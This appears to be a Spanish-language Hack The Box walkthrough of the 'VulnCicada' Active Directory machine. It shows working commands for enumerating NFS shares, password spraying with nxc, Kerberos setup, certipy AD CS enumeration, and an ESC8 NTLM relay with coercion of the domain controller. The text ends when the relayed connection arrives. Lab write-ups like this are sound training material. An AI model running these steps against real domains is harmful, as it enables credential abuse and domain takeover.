---
hidden: true
icon: microsoft
---

# VulnCicada

{% embed url="https://app.hackthebox.com/machines/VulnCicada" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance&#x20;

espace de travail

{% code overflow="wrap" %}
```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.234.48
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3412).png" alt=""><figcaption></figcaption></figure>

scan nmap

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.234.48 -oG allPorts
```
{% endcode %}

> 53,80,88,111,135,139,389,445,464,593,636,2049,3268,3269,3389,5985,9389,49664,49668,60584,60585,60609,60691,61143,61394

<figure><img src="../../.gitbook/assets/image (3413).png" alt=""><figcaption></figcaption></figure>

scan version nmap

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,80,88,111,135,139,389,445,464,593,636,2049,3268,3269,3389,5985,9389,49664,49668,60584,60585,60609,60691,61143,61394 10.129.234.48 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3414).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3415).png" alt=""><figcaption></figcaption></figure>

etc hosts&#x20;

{% code overflow="wrap" %}
```bash
echo '10.129.234.48 cicada.vl DC-JPQ225.cicada.vl' >> /etc/hosts
```
{% endcode %}

vemos que hay el puerto 111 y 2049 vamos a nalizar si hay algun mount

{% code overflow="wrap" %}
```bash
showmount -e 10.129.234.48
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3416).png" alt=""><figcaption></figcaption></figure>

vamos a crear una carpetea en local

{% code overflow="wrap" %}
```bash
sudo mkdir -p /mnt/profiles
```
{% endcode %}

y despeus montarlo

{% code overflow="wrap" %}
```bash
sudo mount -t nfs 10.129.234.48:/profiles /mnt/profiles
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3417).png" alt=""><figcaption></figcaption></figure>

y tenemos estas carpetas que son usuarios validos&#x20;

{% code overflow="wrap" %}
```bash
Administrator
Debra.Wright
Jordan.Francis
Katie.Ward
Richard.Gibbons
Shirley.West
Daniel.Marshall
Jane.Carter
Joyce.Andrews
Megan.Simpson
Rosie.Powell
```
{% endcode %}

y vemos que todos son validos

{% code overflow="wrap" %}
```bash
kerbrute userenum --domain "cicada.vl" --dc 10.129.234.48 users.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3418).png" alt=""><figcaption></figcaption></figure>

hay dos imageens la primera de vacation&#x20;

<figure><img src="../../.gitbook/assets/image (3419).png" alt=""><figcaption></figcaption></figure>

y la de marketing tiene esto los permisos blqoueados vamos a traernos la foo

{% code overflow="wrap" %}
```bash
sudo cp /mnt/profiles/Rosie.Powell/marketing.png .
```
{% endcode %}

y la imagen es esta con un codigo sigueinte Cicada123

<figure><img src="../../.gitbook/assets/image (3420).png" alt=""><figcaption></figcaption></figure>

vamos a hacer brute force para ver si la password es de alguien y perente a rossie powell

{% code overflow="wrap" %}
```bash
nxc smb 10.129.234.48 -u users.txt -p 'Cicada123' --continue-on-success -k
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3421).png" alt=""><figcaption></figcaption></figure>

y vemos que podemos verlo shares

{% code overflow="wrap" %}
```bash
nxc smb 10.129.234.48 -u Rosie.Powell -p 'Cicada123' -k --shares
```
{% endcode %}

vamos a conigurar el kerberos

{% code overflow="wrap" %}
```bash
cat <<EOF > /etc/krb5.conf
[libdefaults]
    default_realm = CICADA.VL
    dns_lookup_kdc = false
    dns_lookup_realm = false

[realms]
    CICADA.VL = {
        kdc = DC-JPQ225.cicada.vl
    }
EOF
```
{% endcode %}

y pedimos un ticket

{% code overflow="wrap" %}
```bash
kinit Rosie.Powell@CICADA.VL
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3422).png" alt=""><figcaption></figcaption></figure>

y nos conectamso

{% code overflow="wrap" %}
```bash
smbclient -L //DC-JPQ225.cicada.vl -N --use-kerberos=required

smbclient '//DC-JPQ225.cicada.vl/CertEnroll' -N --use-kerberos=required
```
{% endcode %}

y vemos que hay este codigo asp que hace lo siguiente

{% code overflow="wrap" %}
```bash
<%
Response.ContentType = "application/x-netscape-revocation"
serialnumber = Request.QueryString
set Admin = Server.CreateObject("CertificateAuthority.Admin")

stat = Admin.IsValidCertificate("DC-JPQ225.cicada.vl\cicada-DC-JPQ225-CA", serialnumber)

if stat = 3 then Response.Write("0") else Response.Write("1") end if
%>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3423).png" alt=""><figcaption></figcaption></figure>

y podemos leer lleno de crt y con nxc vemos que hay un template ls

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.234.48 -u Rosie.Powell -p 'Cicada123' -k -M adcs
```
{% endcode %}

y nos sale el cn siguiente

* cicada-DC-JPQ225-CA

<figure><img src="../../.gitbook/assets/image (3424).png" alt=""><figcaption></figcaption></figure>

vamos a improtar el kerberos.cacche&#x20;

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=/tmp/krb5cc_$(id -u)
```
{% endcode %}

vamos con certipy

{% code overflow="wrap" %}
```bash
certipy find -u Rosie.Powell@CICADA.VL -k -no-pass -target DC-JPQ225.cicada.vl -dc-ip 10.129.234.48 -vulnerable -stdout
```
{% endcode %}

y vemos que es vuln a ESC8 con este CA NAM E cicada-DC-JPQ225-CA el owner es administrator&#x20;

<figure><img src="../../.gitbook/assets/image (3425).png" alt=""><figcaption></figcaption></figure>

ESC8: NTLM Relay to AD CS Web Enrollment

vamos a ver aqui como privesc&#x20;

{% embed url="https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc8-ntlm-relay-to-ad-cs-web-enrollment" %}

aqui la explicacion&#x20;

**ESC8** es un vector de escalada de privilegios en Active Directory Certificate Services (AD CS) que consiste en realizar un ataque de _NTLM relay_ contra las interfaces web de inscripción de certificados (principalmente el endpoint clásico `/certsrv/certfnsh.asp`).&#x20;

La vulnerabilidad surge cuando el servidor web (IIS) que aloja estos servicios acepta autenticación NTLM por defecto y carece de protecciones contra el retransmisor, como _Extended Protection for Authentication_ (EPA), haciendo que el uso de HTTPS por sí solo sea insuficiente para mitigarla.El ataque se ejecuta forzando a una cuenta privilegiada (como la cuenta de máquina de un Controlador de Dominio mediante herramientas como PetitPotam o Coercer) a autenticarse vía NTLM hacia el equipo del atacante. Herramientas como `certipy relay` interceptan esa autenticación y la reenvían al servicio web de inscripción de la CA para suplantar a la víctima y solicitar un certificado válido en su nombre (por ejemplo, usando la plantilla _DomainController_).&#x20;

Finalmente, el atacante utiliza ese certificado obtenido en formato `.pfx` con `certipy auth` para autenticarse mediante Kerberos PKINIT y comprometer el dominio por completo.

**Step 1: Start the Certipy NTLM relay.** The attacker starts Certipy in relay mode on a machine they control, configuring it to target the CA's vulnerable web enrollment endpoint.

*   If relaying a Domain Controller account, it's common to specify the `DomainController` template, as DCs typically have enrollment rights for it:

    ```
    certipy relay \
        -target 'https://10.0.0.50' -template 'DomainController'
    ```
*   If relaying a user account (and expecting to use the default "User" template, or if the template will be auto-detected based on the user), the template can sometimes be omitted or specified:

    ```
    certipy relay -target 'https://10.0.0.50'
    ```

en este caos nos ponemos en escuha en http&#x20;

{% code overflow="wrap" %}
```bash
certipy relay -target 10.129.234.48 -template DomainController
```
{% endcode %}

**Step 2: Coerce authentication from a privileged account to the Certipy relay.** The attacker uses a separate tool (e.g., PetitPotam, Coercer) to force the target (e.g., a Domain Controller `DC.CORP.LOCAL` or a privileged user `Administrator`) to attempt an NTLM authentication against the attacker's machine where Certipy's relay is listening.

_(This step is performed using a tool other than Certipy itself)_.

{% code overflow="wrap" %}
```bash
coercer coerce -l 10.10.14.40 -t 10.129.234.48 -d CICADA.VL -u Rosie.Powell -p Cicada123 --always-continue
```
{% endcode %}

pero no funcona porque nosotros vamos por kerberos

<figure><img src="../../.gitbook/assets/image (3426).png" alt=""><figcaption></figcaption></figure>

vamos a hacerlo con nxc directamente

{% code overflow="wrap" %}
```bash
nxc smb 10.129.234.48 -u Rosie.Powell -p 'Cicada123' -k -M coerce_plus -o LISTENER=10.10.14.40
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3427).png" alt=""><figcaption></figcaption></figure>

y reciinomos la conecion&#x20;

<figure><img src="../../.gitbook/assets/image (3428).png" alt=""><figcaption></figcaption></figure>
